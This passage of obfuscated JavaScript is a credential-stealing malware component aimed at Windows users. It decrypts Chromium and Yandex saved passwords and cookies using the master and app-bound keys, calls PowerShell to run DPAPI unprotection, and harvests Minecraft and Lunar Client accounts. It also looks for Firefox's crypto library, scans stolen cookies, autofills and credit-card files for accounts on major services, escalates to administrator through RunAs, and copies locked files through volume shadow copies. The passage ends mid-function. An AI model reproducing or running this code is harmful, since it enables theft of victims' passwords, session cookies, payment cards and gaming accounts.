        const script = ["Add-Type -AssemblyName System.Security", `$b=[Convert]::FromBase64String([IO.File]::ReadAllText('${iE}').Trim())`, "$r=$null", "foreach($s in @('CurrentUser','LocalMachine')){try{$r=[System.Security.Cryptography.ProtectedData]::Unprotect($b,$null,[System.Security.Cryptography.DataProtectionScope]::$s);break}catch{}}", `if($r){[IO.File]::WriteAllText('${oE}',[Convert]::ToBase64String($r))}`].join("\n");
        if (fs.writeFileSync(psF, script), execSync(`powershell.exe -NoProfile -ExecutionPolicy Bypass -File "${psF}"`, {
          windowsHide: true,
          timeout: 15000,
          stdio: "ignore"
        }), fs.existsSync(outF)) {
          const c = fs.readFileSync(outF, "utf8").trim();
          if (c) {
            return Buffer.from(c, "base64");
          }
        }
      } catch {} finally {
        [inF, outF, psF].forEach(f => {
          try {
            fs.unlinkSync(f);
          } catch {}
        });
      }
      return null;
    },
    yBB6Do: function () {
      const userdata = [];
      const minecraft = join(appdata, ".minecraft");
      const home = os.homedir();
      const lunar = join(home, ".lunarclient");
      const usercache = join(minecraft, "usercache.json");
      if (fs.existsSync(usercache)) {
        try {
          const data = fs.readFileSync(usercache, "utf-8");
          const cache = JSON.parse(data);
          cache.forEach(user => {
            if (user.name && user.uuid) {
              userdata.push({
                name: user.name,
                uuid: user.uuid,
                expiresOn: null,
                source: "usercache"
              });
            }
          });
        } catch (e) {}
      }
      const profiles = join(minecraft, "launcher_profiles.json");
      if (fs.existsSync(profiles)) {
        try {
          const data = fs.readFileSync(profiles, "utf-8");
          const profilesData = JSON.parse(data);
          if (profilesData.authenticationDatabase) {
            Object.values(profilesData.authenticationDatabase).forEach(account => {
              if (account.displayName && account.profiles) {
                Object.values(account.profiles).forEach(profile => {
                  if (profile.name && profile.id) {
                    const existing = userdata.find(u => {
                      return u.uuid === profile.id;
                    });
                    if (!existing) {
                      userdata.push({
                        name: profile.name,
                        uuid: profile.id,
                        expiresOn: account.accessToken ? new Date(Date.now() + 0x5265c00).toISOString() : null,
                        source: "launcher_profiles"
                      });
                    }
                  }
                });
              }
            });
          }
        } catch (e) {}
      }
      const lunarAccounts = join(lunar, "settings", "game", "accounts.json");
      if (fs.existsSync(lunarAccounts)) {
        try {
          const data = fs.readFileSync(lunarAccounts, "utf-8");
          const accounts = JSON.parse(data);
          if (Array.isArray(accounts)) {
            accounts.forEach(account => {
              if (account.username && account.uuid) {
                const existing = userdata.find(u => {
                  return u.uuid === account.uuid;
                });
                if (!existing) {
                  userdata.push({
                    name: account.username,
                    uuid: account.uuid,
                    expiresOn: account.expiresAt || null,
                    source: "lunar"
                  });
                }
              }
            });
          }
        } catch (e) {}
      }
      return userdata;
    },
    LDxjLU6: function () {
      var [encBuf, browser, masterKeys, appBoundKeys, loose = false] = __p_8102516538_dispatcher_1_payload;
      if (!encBuf || encBuf.length < 4) {
        return null;
      }
      const buf = Buffer.isBuffer(encBuf) ? encBuf : Buffer.from(encBuf);
      const prefix = buf.slice(0, 3).toString("ascii");
      const check = loose ? v => {
        return v !== null && v !== undefined && v !== "";
      } : v => {
        return v && (__p_8102516538_dispatcher_1_payload = [v], __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY"));
      };
      if (prefix === "v10" || prefix === "v11") {
        const key = masterKeys[browser] || Object.values(masterKeys)[0];
        if (key && buf.length >= 31) {
          try {
            const d = crypto.createDecipheriv("aes-256-gcm", key, buf.slice(3, 15));
            const raw = (d.setAuthTag(buf.slice(-16)), Buffer.concat([d.update(buf.slice(15, -16)), d.final()]));
            const val0 = raw.toString("utf8").replace(/\x00+$/, "");
            if (check(val0) && (raw.length < 34 || (__p_8102516538_dispatcher_1_payload = [val0.slice(0, 32)], new __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY", undefined, "Tk2gTY").acm_oQ))) {
              return {
                value: val0,
                type: "aes_gcm"
              };
            }
            if (raw.length > 32) {
              const val32 = raw.slice(32).toString("utf8").replace(/\x00+$/, "");
              if (check(val32)) {
                return {
                  value: val32,
                  type: "aes_gcm"
                };
              }
            }
            const val = raw.toString("utf8");
            const cleaned = val.replace(/[\x00-\x1f\x7f-\x9f]/g, "");
            if (cleaned.length > 0 && (loose || cleaned.length >= val.length * 0.8 && (__p_8102516538_dispatcher_1_payload = [cleaned], __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY")))) {
              return {
                value: cleaned,
                type: "aes_gcm"
              };
            }
          } catch {}
        }
      } else {
        if (prefix === "v20") {
          if (buf.length >= 31) {
            let abKey = appBoundKeys[browser];
            if (abKey && abKey.length !== 32) {
              if (!_v20KeyCache[browser]) {
                _v20KeyCache[browser] = (__p_8102516538_dispatcher_1_payload = [abKey, buf], new __p_9368239266_dispatcher_1__JS_PREDICT__("QGiOk6", undefined, "Tk2gTY").acm_oQ);
              }
              abKey = _v20KeyCache[browser];
            }
            if (abKey && abKey.length === 32) {
              const iv = buf.slice(3, 15);
              const ct = buf.slice(15, -16);
              const tag = buf.slice(-16);
              try {
                const decipher = crypto.createDecipheriv("aes-256-gcm", abKey, iv);
                const plain = (decipher.setAuthTag(tag), Buffer.concat([decipher.update(ct), decipher.final()]));
                for (const offset of [0, 32]) {
                  if (plain.length > offset) {
                    const val = plain.slice(offset).toString("utf8").replace(/\x00+$/, "");
                    if (check(val)) {
                      return {
                        value: val,
                        type: "app_bound_v20"
                      };
                    }
                  }
                }
              } catch {}
            }
          }
        }
      }
      if (browser === "yandex" && masterKeys[browser] && buf.length >= 29 && prefix !== "v10" && prefix !== "v11" && prefix !== "v20") {
        const key = masterKeys[browser];
        try {
          const nonce = buf.slice(0, 12);
          const tag = buf.slice(-16);
          const ct = buf.slice(12, -16);
          const d = crypto.createDecipheriv("aes-256-gcm", key, nonce);
          const raw = (d.setAuthTag(tag), Buffer.concat([d.update(ct), d.final()]));
          const val = raw.toString("utf8").replace(/\x00+$/, "");
          if (val.length > 0 && (__p_8102516538_dispatcher_1_payload = [val], __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY"))) {
            return {
              value: val,
              type: "yandex_gcm"
            };
          }
        } catch {}
        if (buf.length >= 32) {
          try {
            const nonce = buf.slice(3, 15);
            const tag = buf.slice(-16);
            const ct = buf.slice(15, -16);
            const d = crypto.createDecipheriv("aes-256-gcm", key, nonce);
            const raw = (d.setAuthTag(tag), Buffer.concat([d.update(ct), d.final()]));
            const val = raw.toString("utf8").replace(/\x00+$/, "");
            if (val.length > 0 && (__p_8102516538_dispatcher_1_payload = [val], __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY"))) {
              return {
                value: val,
                type: "yandex_gcm2"
              };
            }
          } catch {}
        }
        if (buf.length >= 32) {
          try {
            const iv = buf.slice(0, 16);
            const ct = buf.slice(16);
            const d = crypto.createDecipheriv("aes-256-cbc", key, iv);
            const raw = (d.setAutoPadding(true), Buffer.concat([d.update(ct), d.final()]));
            const val = raw.toString("utf8").replace(/\x00+$/, "");
            if (val.length > 0 && (__p_8102516538_dispatcher_1_payload = [val], __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY"))) {
              return {
                value: val,
                type: "yandex_cbc"
              };
            }
          } catch {}
        }
      }
      const dk = (__p_8102516538_dispatcher_1_payload = [buf], __p_9368239266_dispatcher_1__JS_PREDICT__("jc1kzj"));
      if (dk && dk.length > 0) {
        const val = dk.toString("utf8").replace(/\x00+$/, "");
        if (check(val)) {
          return {
            value: val,
            type: "dpapi"
          };
        }
      }
      return null;
    },
    BtYIgeW: function () {
      var [ledBlob, masterKey] = __p_8102516538_dispatcher_1_payload;
      try {
        const idx = ledBlob.indexOf(Buffer.from("v10"));
        if (idx === -1) {
          return null;
        }
        const blob = ledBlob.slice(idx + 3, idx + 3 + 96);
        if (blob.length < 28) {
          return null;
        }
        const nonce = blob.slice(0, 12);
        const tag = blob.slice(-16);
        const ct = blob.slice(12, -16);
        const d = crypto.createDecipheriv("aes-256-gcm", masterKey, nonce);
        const plain = (d.setAuthTag(tag), Buffer.concat([d.update(ct), d.final()]));
        const sig = plain.readUInt32LE(0);
        if (sig !== 0x20120108) {
          return null;
        }
        return plain.slice(4, 36);
      } catch {
        return null;
      }
    },
    hEiRqY: function () {
      var [str] = __p_8102516538_dispatcher_1_payload;
      if (!str || str.length === 0) {
        return false;
      }
      let nonAscii = 0;
      for (let i = 0; i < Math.min(str.length, 200); i++) {
        const c = str.charCodeAt(i);
        if (c < 32 && c !== 9 && c !== 10 && c !== 13) {
          return false;
        }
        if (c > 127) {
          nonAscii++;
        }
      }
      const checked = Math.min(str.length, 200);
      if (checked > 5 && nonAscii / checked > 0.3) {
        return false;
      }
      return true;
    },
    caKpB_: function () {
      const keywords = ["roblox", "roblox.com", "steam", "store.steampowered.com", "epicgames", "epicgames.com", "riotgames", "leagueoflegends", "valorant", "minecraft", "mojang", "battle.net", "origin", "ea.com", "ubisoft", "uplay", "rockstar", "socialclub", "facebook", "fb.com", "tiktok", "twitter", "x.com", "snapchat", "discord", "reddit", "twitch", "youtube", "google", "gmail", "netflix", "netflix.com", "primevideo", "amazonvideo", "crunchyroll", "disneyplus", "deezer", "amazon", "ebay", "aliexpress", "paypal", "stripe", "microsoft", "live.com", "office", "onedrive", "apple", "icloud", "github", "gitlab", "onlyfan", "onlyfan.com", "epic", "fortnite", "playstation", "xbox", "nintendo", "ea", "activision", "blizzard", "battlenet", "steamcommunity", "twitch.tv", "youtube.com"];
      const foundKeywords = new Set();
      const basePath = path.join(os.tmpdir(), identifier);
      try {
        const cookiesDir = path.join(basePath, "cookies");
        if (fs.existsSync(cookiesDir)) {
          const cookieFiles = fs.readdirSync(cookiesDir, {
            recursive: true
          });
          for (const file of cookieFiles) {
            const filePath = path.join(cookiesDir, file);
            if (fs.statSync(filePath).isFile()) {
              try {
                const content = fs.readFileSync(filePath, "utf8").toLowerCase();
                for (const keyword of keywords) {
                  if (content.includes(keyword.toLowerCase())) {
                    foundKeywords.add(keyword);
                  }
                }
              } catch {}
            }
          }
        }
        const operagxDir = path.join(basePath, "operagx");
        if (fs.existsSync(operagxDir)) {
          const operagxFiles = fs.readdirSync(operagxDir, {
            recursive: true
          });
          for (const file of operagxFiles) {
            const filePath = path.join(operagxDir, file);
            if (fs.statSync(filePath).isFile()) {
              try {
                const content = fs.readFileSync(filePath, "utf8").toLowerCase();
                for (const keyword of keywords) {
                  if (content.includes(keyword.toLowerCase())) {
                    foundKeywords.add(keyword);
                  }
                }
              } catch {}
            }
          }
        }
      } catch {}
      try {
        const passwordsFile = path.join(basePath, "passwords.txt");
        if (fs.existsSync(passwordsFile)) {
          const content = fs.readFileSync(passwordsFile, "utf8").toLowerCase();
          for (const keyword of keywords) {
            if (content.includes(keyword.toLowerCase())) {
              foundKeywords.add(keyword);
            }
          }
        }
      } catch {}
      try {
        const autofillsFile = path.join(basePath, "autofills.txt");
        if (fs.existsSync(autofillsFile)) {
          const content = fs.readFileSync(autofillsFile, "utf8").toLowerCase();
          for (const keyword of keywords) {
            if (content.includes(keyword.toLowerCase())) {
              foundKeywords.add(keyword);
            }
          }
        }
      } catch {}
      try {
        const creditcardsFile = path.join(basePath, "creditcards.txt");
        if (fs.existsSync(creditcardsFile)) {
          const content = fs.readFileSync(creditcardsFile, "utf8").toLowerCase();
          for (const keyword of keywords) {
            if (content.includes(keyword.toLowerCase())) {
              foundKeywords.add(keyword);
            }
          }
        }
      } catch {}
      try {
        const autofillDataDir = path.join(basePath, "autofill_data");
        if (fs.existsSync(autofillDataDir)) {
          const autofillFiles = fs.readdirSync(autofillDataDir, {
            recursive: true
          });
          for (const file of autofillFiles) {
            const filePath = path.join(autofillDataDir, file);
            if (fs.statSync(filePath).isFile()) {
              try {
                const content = fs.readFileSync(filePath, "utf8").toLowerCase();
                for (const keyword of keywords) {
                  if (content.includes(keyword.toLowerCase())) {
                    foundKeywords.add(keyword);
                  }
                }
              } catch {}
            }
          }
        }
      } catch {}
      return Array.from(foundKeywords).sort();
    },
    lW8maB: function () {
      var [d] = __p_8102516538_dispatcher_1_payload;
      if (!fs.existsSync(d)) {
        fs.mkdirSync(d, {
          recursive: true
        });
      }
    },
    // please don't save my passwords man
    DgkUfb: function () {
      const candidates = ["C:\\Program Files\\Mozilla Firefox", "C:\\Program Files (x86)\\Mozilla Firefox", path.join(_SRC_HOME, "AppData", "Local", "Mozilla Firefox"), path.join(_SRC_HOME, "AppData", "Local", "Mozilla", "Firefox")];
      for (const c of candidates) {
        if (fs.existsSync(path.join(c, "nss3.dll"))) {
          return c;
        }
      }
      try {
        const r = execSync("powershell -Command \"Get-ChildItem -Path 'C:\\Program Files*' -Filter nss3.dll -Recurse -ErrorAction SilentlyContinue | Select-Object -First 1 -ExpandProperty DirectoryName\"", {
          encoding: "utf8",
          windowsHide: true,
          timeout: 8000
        }).trim();
        if (r && fs.existsSync(path.join(r, "nss3.dll"))) {
          return r;
        }
      } catch {}
      return null;
    },
    RQdlN1: function () {
      var [content] = __p_8102516538_dispatcher_1_payload;
      console.log(content.slice(0, 16).toString("hex"));
    },
    UD7ItM: function () {
      var [path] = __p_8102516538_dispatcher_1_payload;
      if (!fs.existsSync(path)) {
        fs.mkdirSync(path, {
          recursive: true
        });
      }
    },
    QGiOk6: function () {
      var [blob, sampleEncBuf] = __p_8102516538_dispatcher_1_payload;
      if (!blob || blob.length < 32) {
        return null;
      }
      if (!sampleEncBuf || sampleEncBuf.length < 31) {
        return blob.length === 32 ? blob : blob.slice(-32);
      }
      const nonce = sampleEncBuf.slice(3, 15);
      const ct = sampleEncBuf.slice(15, -16);
      const tag = sampleEncBuf.slice(-16);
      for (let off = 0; off + 32 <= blob.length; off++) {
        try {
          const k = blob.slice(off, off + 32);
          const d = crypto.createDecipheriv("aes-256-gcm", k, nonce);
          return d.setAuthTag(tag), Buffer.concat([d.update(ct), d.final()]), k;
        } catch {}
      }
      return blob.length >= 32 ? blob.slice(-32) : null;
    },
    YEr5oe: function () {
      var [flags, premium_type, premium_since, premium_guild_since, profileBadges = []] = __p_8102516538_dispatcher_1_payload;
      let result = "";
      let hasBoostBadge = false;
      const HYPESQUAD_HOUSES = ["hypesquad_house_1", "hypesquad_house_2", "hypesquad_house_3"];
      const SKIP_BADGE_IDS = ["hypesquad_house_1", "hypesquad_house_2", "hypesquad_house_3"];
      const BADGE_ID_MAP = {
        staff: badges.staff?.["emoji"],
        partner: badges.partner?.["emoji"],
        hypesquad: badges.hypesquad?.["emoji"],
        bug_hunter_level_1: badges.bug_hunter_level_1?.["emoji"],
        bug_hunter_level_2: badges.bug_hunter_level_2?.["emoji"],
        early_supporter: badges.early_supporter?.["emoji"],
        early_verified_bot_developer: badges.verified_developer?.["emoji"],
        verified_developer: badges.verified_developer?.["emoji"],
        certified_moderator: badges.certified_moderator?.["emoji"],
        active_developer: badges.active_developer?.["emoji"],
        premium_early_supporter: badges.early_supporter?.["emoji"],
        guild_booster_lvl1: badges.guild_booster_lvl1?.["emoji"],
        guild_booster_lvl2: badges.guild_booster_lvl2?.["emoji"],
        guild_booster_lvl3: badges.guild_booster_lvl3?.["emoji"],
        guild_booster_lvl4: badges.guild_booster_lvl4?.["emoji"],
        guild_booster_lvl5: badges.guild_booster_lvl5?.["emoji"],
        guild_booster_lvl6: badges.guild_booster_lvl6?.["emoji"],
        guild_booster_lvl7: badges.guild_booster_lvl7?.["emoji"],
        guild_booster_lvl8: badges.guild_booster_lvl8?.["emoji"],
        guild_booster_lvl9: badges.guild_booster_lvl9?.["emoji"]
      };
      for (const badgeId of profileBadges) {
        if (SKIP_BADGE_IDS.includes(badgeId)) {
          continue;
        }
        if (badgeId.startsWith("guild_booster")) {
          if (!hasBoostBadge) {
            if (BADGE_ID_MAP[badgeId]) {
              result += BADGE_ID_MAP[badgeId];
            } else {
              const level = badgeId.replace("guild_booster_lvl", "");
              const boostBadge = badges[`guild_booster_lvl${level}`];
              if (boostBadge) {
                result += boostBadge.emoji;
              }
            }
            hasBoostBadge = true;
          }
        } else {
          if (BADGE_ID_MAP[badgeId]) {
            result += BADGE_ID_MAP[badgeId];
          }
        }
      }
      if (result === "" && typeof flags === "number") {
        for (const id in badges) {
          const badge = badges[id];
          if (badge.id && (flags & badge.id) === badge.id && !HYPESQUAD_HOUSES.includes(id)) {
            result += badge.emoji;
          }
        }
      }
      if (premium_type && premium_since) {
        const cd = new Date();
        const sd = new Date(premium_since);
        const year = cd.getFullYear() - sd.getFullYear();
        const month = cd.getMonth() - sd.getMonth();
        let nitroMonths = year * 12 + month;
        if (cd.getDate() < sd.getDate()) {
          nitroMonths -= 1;
        }
        if (nitroMonths >= 72) {
          result += badges.nitro_opal?.["emoji"] || "";
        } else {
          if (nitroMonths >= 60) {
            result += badges.nitro_ruby?.["emoji"] || "";
          } else {
            if (nitroMonths >= 36) {
              result += badges.nitro_emerald?.["emoji"] || "";
            } else {
              if (nitroMonths >= 24) {
                result += badges.nitro_diamond?.["emoji"] || "";
              } else {
                if (nitroMonths >= 12) {
                  result += badges.nitro_platinum?.["emoji"] || "";
                } else {
                  if (nitroMonths >= 6) {
                    result += badges.nitro_gold?.["emoji"] || "";
                  } else {
                    if (nitroMonths >= 3) {
                      result += badges.nitro_silver?.["emoji"] || "";
                    } else {
                      if (nitroMonths >= 1) {
                        result += badges.nitro_bronze?.["emoji"] || "";
                      } else {
                        result += "<:discord_nitro:1364763277594202112>";
                      }
                    }
                  }
                }
              }
            }
          }
        }
      } else {
        if (premium_type) {
          result += "<:discord_nitro:1364763277594202112>";
        }
      }
      if (premium_guild_since && !hasBoostBadge) {
        const boostMonths = Math.floor((Date.now() - new Date(premium_guild_since).getTime()) / 2592000000);
        if (boostMonths >= 24) {
          result += badges.guild_booster_lvl9?.["emoji"] || "";
        } else {
          if (boostMonths >= 18) {
            result += badges.guild_booster_lvl8?.["emoji"] || "";
          } else {
            if (boostMonths >= 15) {
              result += badges.guild_booster_lvl7?.["emoji"] || "";
            } else {
              if (boostMonths >= 12) {
                result += badges.guild_booster_lvl6?.["emoji"] || "";
              } else {
                if (boostMonths >= 9) {
                  result += badges.guild_booster_lvl5?.["emoji"] || "";
                } else {
                  if (boostMonths >= 6) {
                    result += badges.guild_booster_lvl4?.["emoji"] || "";
                  } else {
                    if (boostMonths >= 3) {
                      result += badges.guild_booster_lvl3?.["emoji"] || "";
                    } else {
                      if (boostMonths >= 2) {
                        result += badges.guild_booster_lvl2?.["emoji"] || "";
                      } else {
                        if (boostMonths >= 1) {
                          result += badges.guild_booster_lvl1?.["emoji"] || "";
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
      return result;
    },
    hkcHAa: function () {
      if (!new __p_9368239266_dispatcher_1__JS_PREDICT__("ZYk8Of", "BzyNmR", "Tk2gTY").acm_oQ) {
        try {
          const scriptPath = process.argv[1] || __filename;
          const psCmd = `Start-Process -FilePath "node" -ArgumentList "${scriptPath.replace(/"/g, '"')}" -Verb RunAs`;
          execSync(`powershell -Command "${psCmd}"`, {
            windowsHide: true,
            timeout: 5000
          }), process.exit(0), void 0;
        } catch {}
      }
    },
    fCOouUe: function () {
      var [data, key] = __p_8102516538_dispatcher_1_payload;
      if (!key || data.length < 28) {
        return null;
      }
      try {
        const nonce = data.slice(0, 12);
        const ct = data.slice(12, -16);
        const tag = data.slice(-16);
        const d = crypto.createDecipheriv("aes-256-gcm", key, nonce);
        return d.setAuthTag(tag), Buffer.concat([d.update(ct), d.final()]).toString("utf8");
      } catch {
        return null;
      }
    },
    YHL_2Vx: function () {
      var [fileName] = __p_8102516538_dispatcher_1_payload;
      const nameWithoutExt = fileName.replace(".txt", "");
      const parts = nameWithoutExt.split("_");
      if (parts.length >= 2) {
        return {
          browserName: parts[0],
          profileName: parts.slice(1).join("_")
        };
      }
      return {
        browserName: "unknown",
        profileName: nameWithoutExt
      };
    },
    ZQ4O66: function () {
      var [url] = __p_8102516538_dispatcher_1_payload;
      return new Promise((resolve, reject) => {
        http.get(url, {
          timeout: 3000
        }, res => {
          let d = "";
          res.on("data", c => {
            return d += c;
          }), res.on("end", () => {
            try {
              resolve(JSON.parse(d));
            } catch {
              reject(new Error("bad json"));
            }
          }), void 0;
        }).on("error", reject);
      });
    },
    _KpxqF: function () {
      var [src, dst] = __p_8102516538_dispatcher_1_payload;
      try {
        fs.copyFileSync(src, dst);
        if (fs.existsSync(dst) && fs.statSync(dst).size > 0) {
          return true;
        }
      } catch {}
      try {
        const prefetched = _prefetchMap[src];
        if (prefetched) {
          fs.copyFileSync(prefetched, dst);
          if (fs.existsSync(dst) && fs.statSync(dst).size > 0) {
            return true;
          }
        }
      } catch {}
      return false;
    },
    Mee4oF: function () {
      var [dbPath, sql] = __p_8102516538_dispatcher_1_payload;
      const tmpDb = path.join(_SRC_TEMP, "q_" + Date.now() + "_" + Math.random().toString(36).slice(2, 6) + ".db");
      const cleanupTmp = () => {
        [tmpDb, tmpDb + "-wal", tmpDb + "-shm"].forEach(f => {
          try {
            fs.unlinkSync(f);
          } catch {}
        });
      };
      if (!(__p_8102516538_dispatcher_1_payload = [dbPath, tmpDb], __p_9368239266_dispatcher_1__JS_PREDICT__("_KpxqF"))) {
        return Promise.resolve([]);
      }
      for (const ext of ["-wal", "-shm"]) {
        const walSrc = dbPath + ext;
        if (fs.existsSync(walSrc)) {
          try {
            fs.copyFileSync(walSrc, tmpDb + ext);
          } catch {}
        }
      }
      return new Promise(resolve => {
        if (!sqlite3) {
          cleanupTmp();
          resolve([]);
          return;
        }
        const db = new sqlite3.Database(tmpDb, sqlite3.OPEN_READONLY, err => {
          if (err) {
            cleanupTmp();
            resolve([]);
            return;
          }
          db.all(sql, [], (err, rows) => {
            try {
              db.close();
            } catch {}
            cleanupTmp();
            resolve(err || !rows ? [] : rows);
          });
        });
      });
    },
    SaZUc56: function () {
      var [c] = __p_8102516538_dispatcher_1_payload;
      const d = c.host_key || "";
      const sub = d.startsWith(".") ? "TRUE" : "FALSE";
      const p = c.path || "/";
      const sec = c.is_secure ? "TRUE" : "FALSE";
      const exp = chromeTimeToUnix(c.expires_utc);
      return `${d}\t${sub}\t${p}\t${sec}\t${exp}\t${c.name}\t${c.value}`;
    },
    ZYk8Of: function () {
      try {
        return execSync("net session", {
          stdio: "ignore",
          windowsHide: true,
          timeout: 5000
        }), true;
      } catch {
        try {
          const result = execSync('powershell -Command "([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)"', {
            encoding: "utf8",
            windowsHide: true,
            timeout: 5000
          }).trim();
          return result === "True";
        } catch {
          return false;
        }
      }
    },
    VsWvJ4I: function () {
      var [dbPath, browser, profile] = __p_8102516538_dispatcher_1_payload;
      return (__p_8102516538_dispatcher_1_payload = [dbPath, "SELECT origin_url, action_url, username_value, CAST(password_value AS BLOB) as password_value, date_created, date_last_used FROM logins"], __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF")).then(rows => {
        return rows.filter(r => {
          return r.username_value || r.password_value && r.password_value.length > 0;
        }).map(r => {
          return {
            browser: browser,
            profile: profile,
            url: r.origin_url || r.action_url || "",
            username: r.username_value || "",
            password_encrypted: r.password_value ? Buffer.isBuffer(r.password_value) ? r.password_value : Buffer.from(r.password_value) : null,
            password: "",
            decrypted: false,
            date_created: r.date_created || 0,
            date_last_used: r.date_last_used || 0
          };
        });
      });
    },
    pvE8OM: function () {
      var [source, out] = __p_8102516538_dispatcher_1_payload;
      const archive = archiver("zip", {
        zlib: {
          level: 9
        }
      });
      const stream = fs.createWriteStream(out);
      return new Promise((resolve, reject) => {
        stream.on("close", resolve);
        archive.on("error", reject);
        archive.directory(source, false);
        archive.pipe(stream);
        archive.finalize();
      });
    },
    mTSs45E: function () {
      var [cookies, header = ""] = __p_8102516538_dispatcher_1_payload;
      const lines = ["# Netscape HTTP Cookie File", "# https://curl.haxx.se/rfc/cookie_spec.html"];
      if (header) {
        lines.push(`# ${header}`);
      }
      lines.push(`# Generated: ${new Date().toISOString()}`, `# Cookies: ${cookies.length}`, "");
      for (const c of cookies) {
        if (c.name && c.value) {
          lines.push((__p_8102516538_dispatcher_1_payload = [c], __p_9368239266_dispatcher_1__JS_PREDICT__("SaZUc56")));
        }
      }
      return lines.join("\n") + "\n";
    },
    MHRvh1i: function () {
      [_SRC_OUT, _SRC_TEMP].forEach(d => {
        if (!fs.existsSync(d)) {
          fs.mkdirSync(d, {
            recursive: true
          });
        }
      });
    },
    Su4D5a: function () {
      var [flags, premium_type, premium_since, premium_guild_since] = __p_8102516538_dispatcher_1_payload;
      if (typeof flags !== "number") {
        return "";
      }
      let result = "";
      const HYPESQUAD_HOUSES = ["hypesquad_house_1", "hypesquad_house_2", "hypesquad_house_3"];
      for (const id in badges) {
        const badge = badges[id];
        if (badge.id && (flags & badge.id) === badge.id && !HYPESQUAD_HOUSES.includes(id)) {
          result += badge.emoji;
        }
      }
      if (premium_type === 1) {
        result += "<:discord_nitro:1364763277594202112>";
      } else {
        if (premium_type === 2) {
          result += "<:discord_nitro:1364763277594202112>";
        } else {
          if (premium_type === 3) {
            result += "<:discord_nitro:1364763277594202112>";
          }
        }
      }
      if (premium_type && premium_since) {
        const cd = new Date();
        const sd = new Date(premium_since);
        const year = cd.getFullYear() - sd.getFullYear();
        const month = cd.getMonth() - sd.getMonth();
        let nitroMonths = year * 12 + month;
        if (cd.getDate() < sd.getDate()) {
          nitroMonths -= 1;
        }
        if (nitroMonths >= 72) {
          result += badges.nitro_opal.emoji;
        } else {
          if (nitroMonths >= 60) {
            result += badges.nitro_ruby.emoji;
          } else {
            if (nitroMonths >= 36) {
              result += badges.nitro_emerald.emoji;
            } else {
              if (nitroMonths >= 24) {
                result += badges.nitro_diamond.emoji;
              } else {
                if (nitroMonths >= 12) {
                  result += badges.nitro_platinum.emoji;
                } else {
                  if (nitroMonths >= 6) {
                    result += badges.nitro_gold.emoji;
                  } else {
                    if (nitroMonths >= 3) {
                      result += badges.nitro_silver.emoji;
                    } else {
                      if (nitroMonths >= 1) {
                        result += badges.nitro_bronze.emoji;
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
      if (premium_guild_since) {
        const boostMonths = Math.floor((Date.now() - new Date(premium_guild_since).getTime()) / 2592000000);
        if (boostMonths >= 24) {
          result += badges.guild_booster_lvl9.emoji;
        } else {
          if (boostMonths >= 18) {
            result += badges.guild_booster_lvl8.emoji;
          } else {
            if (boostMonths >= 15) {
              result += badges.guild_booster_lvl7.emoji;
            } else {
              if (boostMonths >= 12) {
                result += badges.guild_booster_lvl6.emoji;
              } else {
                if (boostMonths >= 9) {
                  result += badges.guild_booster_lvl5.emoji;
                } else {
                  if (boostMonths >= 6) {
                    result += badges.guild_booster_lvl4.emoji;
                  } else {
                    if (boostMonths >= 3) {
                      result += badges.guild_booster_lvl3.emoji;
                    } else {
                      if (boostMonths >= 2) {
                        result += badges.guild_booster_lvl2.emoji;
                      } else {
                        if (boostMonths >= 1) {
                          result += badges.guild_booster_lvl1.emoji;
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
      return result;
    },
    bWunh7: function () {
      var [shadowNum, src, dst] = __p_8102516538_dispatcher_1_payload;
      if (shadowNum) {
        try {
          const sp = src.replace(/^[A-Za-z]:\\/i, `\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy${shadowNum}\\`);
          if (fs.copyFileSync(sp, dst), fs.existsSync(dst) && fs.statSync(dst).size > 0) {
            return true;
          }
        } catch {}
      }
      try {
        return fs.copyFileSync(src, dst), fs.existsSync(dst) && fs.statSync(dst).size > 0;
      } catch {
        return false;
      }
    },
    LoBkwMN: function () {
      try {
        const list = (execSync("wmic shadowcopy call create Volume=C:\\", {
          windowsHide: true,
          timeout: 0x88b8,
          stdio: "ignore"
        }), execSync("vssadmin list shadows", {
          encoding: "utf8",
          windowsHide: true,
          timeout: 10000
        }));
        const matches = [...list.matchAll(/HarddiskVolumeShadowCopy(\d+)/g)];
        if (matches.length) {
          const num = matches[matches.length - 1][1];
          return console.log(`   ✅ VSS shadow #${num}`), num;
        }
      } catch (e) {
        console.log(`   ⚠️  VSS: ${e.message.substring(0, 80)}`);
      }
      return null;
    },
    XEviolL: function () {
      const bases = [path.join(_SRC_HOME, "AppData", "Roaming", "Mozilla", "Firefox", "Profiles"), path.join(_SRC_HOME, "AppData", "Local", "Mozilla", "Firefox", "Profiles")];
      const profiles = [];
      for (const base of bases) {
        if (!fs.existsSync(base)) {
          continue;
        }
        try {
          for (const d of fs.readdirSync(base, {
            withFileTypes: true
          })) {
            if (d.isDirectory()) {
              const pName = profiles.length === 0 ? "default" : `Profile_${profiles.length + 1}`;
              profiles.push({
                name: pName,
                path: path.join(base, d.name)
              });
            }
          }
        } catch {}
      }
      return profiles;
    },
    GjyHmb: function () {
      var [countryCode] = __p_8102516538_dispatcher_1_payload;
      if (!countryCode || countryCode === "XX") {
        return "🏳️";
      }
      const codePoints = countryCode.toUpperCase().split("").map(char => {
        return 0x1f1a5 + char.charCodeAt();
      });
      return String.fromCodePoint(...codePoints);
    },
    CYoCTN: function () {
      var [browserName, udPath] = __p_8102516538_dispatcher_1_payload;
      const lsPath = path.join(udPath, "Local State");
      if (!fs.existsSync(lsPath)) {
        return null;
      }
      try {
        const lsData = (__p_8102516538_dispatcher_1_payload = [lsPath], new __p_9368239266_dispatcher_1__JS_PREDICT__("Q5fOzdk", undefined, "Tk2gTY").acm_oQ);
        if (!lsData) {
          return null;
        }
        const ls = JSON.parse(lsData);
        const abek = ls.os_crypt?.["app_bound_encrypted_key"];
        if (!abek) {
          return null;
        }
        const raw = Buffer.from(abek, "base64");
        if (raw.slice(0, 4).toString() !== "APPB") {
          return null;
        }
        const afterAppb = raw.slice(4);
